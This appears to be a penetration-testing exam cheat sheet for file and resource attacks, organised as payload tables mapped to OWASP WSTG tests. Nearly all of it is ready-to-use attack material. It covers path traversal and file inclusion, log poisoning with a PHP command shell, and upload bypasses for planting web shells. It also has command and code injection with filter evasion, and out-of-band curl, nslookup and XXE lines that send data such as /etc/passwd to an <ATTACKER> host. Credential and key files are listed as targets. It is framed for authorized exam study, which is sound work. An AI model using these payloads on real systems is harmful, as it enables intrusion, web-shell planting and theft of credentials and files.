# Phase 4 — File & Resource Attacks: Reference Matrix

**Format 2 of 3 — tabular, non-linear.** No fixed reading order: find your row, read across, act. Built for scanning mid-exam rather than reading once beforehand. Authorized targets only.

---

## 0. Scope (per `ine-to-wstg.md`)

| WSTG ID | Covers | Table below |
|---|---|---|
| `WSTG-ATHZ-01` | Directory traversal / local & remote file inclusion | 2, 3 |
| `WSTG-INPV-07` | XML injection / XXE | 2, 6 |
| `WSTG-INPV-11` | Code injection (app interpreter) | 2, 5 |
| `WSTG-INPV-12` | OS command injection | 2, 5 |
| `WSTG-CONF-03` | File extension handling | 7 |
| `WSTG-CONF-04` | Backup and unreferenced files | 7 |
| `WSTG-CONF-09` | File permission | 9 |
| `WSTG-BUSL-08` | Upload of unexpected file types | 4 |
| `WSTG-BUSL-09` | Upload of malicious files | 4 |
| `WSTG-CONF-11` | Subdomain takeover — mapped here, but actually Phase 1's territory | — |

## 1. Entry point → first test

| Entry point looks like | First test | Table |
|---|---|---|
| Parameter names a file/path (`file=`, `page=`, `doc=`) | Traversal payload | 3 |
| Upload form (avatar, document, import) | Legitimate file, then a shell | 4 |
| Feature visibly shells out (ping, convert, report) | Command separator | 5 |
| Endpoint accepts XML/SOAP/SVG/office doc | `DOCTYPE`+`SYSTEM` entity | 6 |
| Nothing obvious | Fuzz for backups/extensions | 7 |

## 2. Response → meaning → next

| Response | Meaning | Next |
|---|---|---|
| Real file content renders | Traversal/LFI confirmed | Table 3 escalation rows |
| Encoded/double-encoded variant works, plain doesn't | Single-pass or pre-decode filter | Use that variant, continue |
| Uploaded file reachable, executes as code | Upload RCE confirmed | Done |
| Uploaded file reachable, served static | Execution blocked at that path | Table 4 bypass rows |
| Command output renders | In-band command injection | Done |
| Only timing differs on a true delay | Blind command injection | Table 5 blind rows |
| Entity value reflects / error names file | XXE in-band | Table 6 |
| Nothing reflects from XML payload | Possible blind/OOB XXE | Table 6 OOB row |
| Identical / `403` / generic error | Filter or wrong context | Table 8 |

## 3. Path traversal & LFI payload bank

| Need | Payload |
|---|---|
| Basic, Linux | `../../../etc/passwd` |
| Basic, Windows | `..\..\..\windows\win.ini` |
| URL-encoded | `%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd` |
| Double URL-encoded | `%252e%252e%252f%252e%252e%252f%252e%252e%252fetc%252fpasswd` |
| Non-recursive strip bypass | `....//....//....//etc/passwd` |
| Null byte (legacy PHP < 5.3.4) | `../../../etc/passwd%00.jpg` |
| "Starts with base path" bypass | `<WEBROOT>/../../../etc/passwd` |
| Read source (PHP, no risk) | `php://filter/convert.base64-encode/resource=<FILE>` |
| Execute via log poisoning | `User-Agent: <?php system($_GET['cmd']); ?>` then include `.../var/log/apache2/access.log&cmd=id` |
| Execute via session poisoning | Session value = payload, then include `.../sess_<PHPSESSID>&cmd=id` |
| Execute via remote wrapper (needs `allow_url_include=On`) | `php://input`, `data://text/plain;base64,<PAYLOAD>`, `http://<ATTACKER>/shell.txt` |

**Sensitive files:** Linux — `/etc/passwd`, `/etc/shadow`, `/proc/self/environ`, `~/.ssh/id_rsa`, app `.env`/`config.php`. Windows — `win.ini`, `C:\inetpub\wwwroot\web.config`, `C:\Windows\System32\drivers\etc\hosts`.

## 4. File upload bypass bank

| Layer blocking you | Bypass |
|---|---|
| `Content-Type` check only | Swap to `image/jpeg`/`image/png`, keep the real payload |
| Extension blacklist | Alternate extension still executed: `.phtml`, `.php3/4/5`, `.phar`, case variants (`.pHp`) |
| Legacy string handling | Null byte (`shell.php%00.jpg`), trailing dot/space (`shell.php.`, `shell.php%20`) |
| Execution blocked in upload directory | `filename="../../../../var/www/html/shell.php"` |
| Apache, arbitrary filenames accepted | Upload `.htaccess`: `AddType application/x-httpd-php .jpg` |
| Magic-byte / content inspection | `GIF89a;<?php ... ?>`, or `exiftool -Comment='<?php ... ?>' image.jpg` |
| Post-upload validation window | Race: upload + request in a tight loop before deletion/scan completes |

Always confirm with real command output (`?cmd=id`), not a `200`.

## 5. Command / code injection payload bank

| Need | Payload |
|---|---|
| Separator, Linux | `; id`, `\| id`, `\|\| id`, `&& id`, `` `id` ``, `$(id)` |
| Separator, Windows `cmd.exe` | `& id`, `&& id`, `\| id` |
| Blind confirm, Linux | `; ping -c 10 127.0.0.1` |
| Blind confirm, Windows | `& ping -n 10 127.0.0.1` |
| Blind extraction, redirect | `; whoami > /var/www/static/out.txt` |
| Blind extraction, OOB (same subnet only) | `; curl http://<ATTACKER>/$(whoami)`, `; nslookup $(whoami).<ATTACKER>` |
| Filter evades space/keyword block | `${IFS}` instead of space; `c''at /etc/pa''sswd` |
| Code injection, PHP sink | `;phpinfo();` |
| Code injection, Python sink | `__import__('os').system('id')` |
| Code injection, Node sink | `require('child_process').execSync('id')` |

`WSTG-INPV-12` (OS shell) vs `WSTG-INPV-11` (app interpreter) need different payload families — confirm which sink applies before picking a row.

## 6. XXE payload bank

| Need | Payload |
|---|---|
| Classic file read | `<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]><data>&xxe;</data>` |
| SSRF variant | Same, `SYSTEM` target = internal URL instead of file path |
| XInclude (only a value is controlled) | `<xi:include xmlns:xi="http://www.w3.org/2001/XInclude" parse="text" href="file:///etc/passwd"/>` |
| Blind/OOB (nothing reflects) | External DTD on a same-subnet listener, chained via parameter entity — see below |
| Carrier is SVG, not raw XML | Same entities inside the SVG's `<!DOCTYPE>`, rendered as an image |
| Carrier is DOCX/XLSX/PPTX | Edit the inner `.xml` part of the zip archive, re-zip, upload |

```xml
<!-- evil.dtd, hosted on YOUR listener, same subnet only -->
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://<ATTACKER>/?x=%file;'>">
%eval; %exfil;
```
```xml
<!DOCTYPE foo [ <!ENTITY % xxe SYSTEM "http://<ATTACKER>/evil.dtd"> %xxe; ]>
```

Kali has no internet on exam day: `<ATTACKER>` is a same-subnet host, never a public service.

## 7. Enumeration bank (no injection)

| What | How |
|---|---|
| Backup suffixes | `.bak .old .orig .swp .save .zip .tar.gz ~` appended to known filenames |
| Leftover folders | `.git/`, `.svn/`, `.DS_Store` |
| Config leaks | `.env`, `config.php.bak`, `web.config.bak`, `wp-config.php~` |
| Extension handling (`WSTG-CONF-03`) | Request a known script extension directly: executed vs. served as plain text |
| Automated sweep | `ffuf -u "http://<VHOST>/FUZZ" -w raft-small-extensions.txt -mc 200` |

## 8. Troubleshooting

| Symptom | Action |
|---|---|
| No signal on any traversal variant | Try the other OS's separator once, then drop the parameter |
| Traversal confirmed, every escalation fails | Re-check backend is really PHP, the log/session path for this distro, `allow_url_include` |
| Upload stores but never executes | Confirm which extensions actually run (Table 7) before assuming the filter is unbeatable |
| Separator causes no visible change | Confirm with timing before concluding no injection |
| XML reflects nothing | Try XInclude or blind/OOB; confirm listener is reachable first |
| `403` / generic error | Filter/WAF — Phase 8's encoding bypass |
| Tool misses or target lags | Re-confirm manually first; one instance at a time |

## 9. File permission (`WSTG-CONF-09`) — consequence, not entry point

Once a file/directory is reachable via any table above, check: directory listing enabled? Upload folder world-writable? Backup readable with no auth? Record as impact on the existing finding, not a new technique.
